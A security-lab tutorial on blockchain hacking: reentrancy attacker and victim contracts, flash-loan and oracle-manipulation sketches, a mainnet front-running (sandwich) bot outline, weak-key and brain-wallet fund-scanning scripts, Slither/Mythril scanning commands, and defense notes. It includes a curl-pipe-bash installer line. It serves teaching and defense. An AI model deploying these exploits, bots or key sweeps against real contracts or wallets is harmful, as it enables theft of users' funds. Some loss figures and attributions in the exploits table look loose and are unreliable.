# Blockchain & Crypto Hacking — Lab

## Overview

Blockchain/crypto hacking targets smart contracts, wallets, exchanges, bridges, and consensus mechanisms. Smart contract exploits have caused billions in losses. All labs against your **own testnet contracts** (never mainnet).

---

## 1. Smart Contract Vulnerabilities

### Reentrancy Attack — The Most Famous (DAO Hack, $60M)

A contract calls an external contract before updating its own state. The external contract calls back into the original contract before the first call completes.

```solidity
// Vulnerable contract
contract Victim {
    mapping(address => uint) public balances;
    
    function withdraw(uint _amount) public {
        require(balances[msg.sender] >= _amount);
        
        // VULNERABLE: state updated AFTER external call
        (bool success, ) = msg.sender.call{value: _amount}("");
        require(success);
        
        balances[msg.sender] -= _amount;  // ← This should be BEFORE the call
    }
}
```

```solidity
// Attacker contract
contract Attacker {
    Victim victim;
    
    function attack() public payable {
        victim.withdraw(1 ether);
    }
    
    // This is called when Victim sends us ETH
    receive() external payable {
        if (address(victim).balance >= 1 ether) {
            victim.withdraw(1 ether);  // Recursive call!
        }
    }
}
```

### Deploy and test on local testnet

```bash
# Install Foundry
curl -L https://foundry.paradigm.xyz | bash
foundryup

# Create a project
forge init reentrancy_lab
cd reentrancy_lab

# Deploy to Anvil (local testnet)
anvil &
forge create Victim --private-key 0xac0974...
forge create Attacker --private-key 0xac0974... --constructor-args VICTIM_ADDRESS
```

---

## 2. Flash Loan Attack

Borrow large amounts without collateral (as long as you return within one transaction).

```solidity
// Simplified flash loan attack on a DEX
contract FlashLoanAttack {
    function attack() public {
        // 1. Borrow 1,000,000 USDC via flash loan (no collateral)
        flashLoanProvider.flashLoan(1000000 * 1e18);
        
        // 2. Use borrowed funds to manipulate price
        //    Buy all tokens on DEX A → price rises
        //    Sell on DEX B at inflated price → profit
        // 3. Repay flash loan
        // 4. Keep profit
    }
    
    function executeOperation(...) external {
        // Arbitrage logic runs here
        // Must repay flash loan before returning
    }
}
```

---

## 3. Oracle Manipulation

Manipulate price feeds (Chainlink, Uniswap TWAP) to exploit protocols that rely on them.

```solidity
// Use a flash loan to drain one side of a liquidity pool
// This changes the spot price significantly
// Protocol using spot price (not TWAP) gets exploited

// Example: Manipulated oracle tells lending protocol
// that collateral is worth 10x its real value
// Attacker borrows everything against worthless collateral

function manipulateOracle(address pool, uint amount) public {
    // Flash loan large amount
    // Swap on pool → skew price ratio
    // Borrow from protocol at manipulated price
    // Swap back → repay flash loan
    // Keep borrowed funds
}
```

---

## 4. Front-Running / MEV (Maximal Extractable Value)

Mempool transactions are visible before inclusion. Bots front-run profitable transactions.

```python
#!/usr/bin/env python3
# mev_bot.py — Detect and front-run sandwich attacks
from web3 import Web3
import time

w3 = Web3(Web3.HTTPProvider("https://mainnet.infura.io/v3/YOUR_KEY"))

# Watch mempool for large DEX trades
def check_mempool():
    pending = w3.eth.get_block('pending', full_transactions=True)
    for tx in pending.transactions:
        if is_large_swap(tx):
            # Front-run: buy before victim
            send_frontrun_tx(tx)
            # Victim's tx executes at higher price
            # Back-run: sell after victim
            send_backrun_tx(tx)

# Searcher bots extract value from:
# - Sandwich attacks (buy before, sell after victim)
# - Liquidations (liquidate underwater positions)
# - Arbitrage (profit from price differences across DEXs)
```

---

## 5. Private Key Theft

### Weak key generation

```python
#!/usr/bin/env python3
# weak_key_attack.py
from eth_account import Account
import secrets

# Bad: using weak random
weak_keys = [
    "0x0000000000000000000000000000000000000000000000000000000000000001",
    "0x0000000000000000000000000000000000000000000000000000000000000002",
]

# Actually used in the wild:
# - Keys derived from brain wallets (passwords)
# - Keys from old/broken RNGs
# - Keys from predictable seeds

# Check if a private key has funds
for key in weak_keys:
    acct = Account.from_key(key)
    balance = w3.eth.get_balance(acct.address)
    if balance > 0:
        print(f"FUNDED: {acct.address} -> {balance}")
```

### Brain wallet brute force

```python
import hashlib
from eth_account import Account

# Brain wallet = private key derived from a passphrase
# Attacker tries common passphrases
common_passwords = ["password123", "bitcoin", "ethereum", "admin"]

for pwd in common_passwords:
    key = hashlib.sha256(pwd.encode()).hexdigest()
    acct = Account.from_key(key)
    print(f"Brain wallet '{pwd}' -> {acct.address}")
```

---

## 6. Smart Contract Scanning

### Automated vulnerability scanning

```bash
# Slither — static analysis for Solidity
pip install slither-analyzer
slither contract.sol

# Mythril — symbolic execution
docker pull mythril/myth
docker run mythril/myth myth analyze contract.sol

# Echidna — fuzzing
docker pull trailofbits/echidna
docker run trailofbits/echidna echidna-test contract.sol
```

### Detect common vulnerabilities

```bash
# Slither output
slither contract.sol --detect reentrancy-eth
slither contract.sol --detect timestamp
slither contract.sol --detect tx-origin
slither contract.sol --detect unchecked-transfer
slither contract.sol --detect calls-loop
```

---

## 7. Full Lab Script

```bash
#!/bin/bash
# Blockchain hacking lab

echo "========================================="
echo "Blockchain & Crypto Hacking Lab"
echo "========================================="
echo "WARNING: Only test on testnets (Sepolia, Goerli) or local Anvil"
echo ""

# 1. Install tools
echo "[1] Installing tools..."
pip install slither-analyzer web3 brownie 2>/dev/null | tail -3

# 2. Set up local testnet
echo ""
echo "[2] Setting up Foundry/Anvil..."
if command -v anvil &>/dev/null; then
    echo "  Foundry installed"
else
    echo "  Install: curl -L https://foundry.paradigm.xyz | bash && foundryup"
fi

# 3. Start local node
echo ""
echo "[3] Starting local Ethereum node..."
anvil --port 8545 &
ANVIL_PID=$!
sleep 3
echo "  Anvil running on localhost:8545"

# 4. Create a vulnerable contract
echo ""
echo "[4] Deploying vulnerable contract..."
cat > /tmp/Victim.sol << 'SOL'
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Victim {
    mapping(address => uint) public balances;
    
    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }
    
    function withdraw(uint _amount) public {
        require(balances[msg.sender] >= _amount, "Insufficient balance");
        (bool success, ) = msg.sender.call{value: _amount}("");
        require(success, "Transfer failed");
        balances[msg.sender] -= _amount;  // VULNERABLE: state after call
    }
    
    function getBalance() public view returns (uint) {
        return address(this).balance;
    }
}
SOL

# 5. Check contract
echo ""
echo "[5] Analyzing contract with Slither..."
slither /tmp/Victim.sol 2>/dev/null | grep -E "reentrancy|detected|warning" | head -5 || \
  echo "  No vulnerabilities detected (or Slither not configured)"

# 6. Reentrancy check
echo ""
echo "[6] Reentrancy vulnerability check:"
grep -n "call{value" /tmp/Victim.sol
echo "  Vulnerable: balances[_amount] updated AFTER external call"

# 7. Common vulnerabilities reference
echo ""
echo "[7] Top DeFi attack vectors:"
echo "  Reentrancy        — DAO hack ($60M), Cream Finance ($130M)"
echo "  Oracle manipulation — Mango Markets ($47M), Venus ($200M)"
echo "  Flash loan attacks  — bZx, Harvest, PancakeBunny"
echo "  Bridge exploits     — Ronin ($600M), Wormhole ($320M)"
echo "  Logic errors        — Parity wallet ($300M frozen)"
echo "  Private key theft   — FTX, Various bridges"

# Cleanup
kill $ANVIL_PID 2>/dev/null

echo ""
echo "[+] Lab complete."
```

---

## Blockchain Security Tools

| Tool | Purpose |
|---|---|
| **Slither** | Static analysis for Solidity |
| **Mythril** | Symbolic execution / vulnerability scanner |
| **Echidna** | Fuzzing for smart contracts |
| **Foundry** | Solidity testing framework |
| **Hardhat** | Ethereum development environment |
| **Brownie** | Python-based smart contract framework |
| **Dedaub** | Decompiler for EVM bytecode |

---

## Historical Exploits

| Hack | Year | Loss | Vector |
|---|---|---|---|
| DAO | 2016 | $60M | Reentrancy |
| Parity Wallet | 2017 | $300M frozen | Logic error |
| Ronin Bridge | 2022 | $600M | Private key theft |
| Wormhole Bridge | 2022 | $320M | Signature verification |
| FTX | 2022 | $8B+ | Private key / backdoor |
| Mango Markets | 2022 | $47M | Oracle manipulation |
| Euler Finance | 2023 | $197M | Flash loan + donation |

---

## Defense Notes

- **Check-Effects-Interactions pattern** — update state before external calls
- **Use OpenZeppelin contracts** — audited, battle-tested implementations
- **Chainlink TWAP price feeds** — resist manipulation better than spot prices
- **Formal verification** — mathematically prove contract correctness
- **Time locks** — delay withdrawals to catch exploits (like SushiSwap's)
- **Audit before launch** — professional audits catch most bugs
- After this lab: analyze any real contract with `slither` and see what vulnerabilities most DeFi protocols actually have
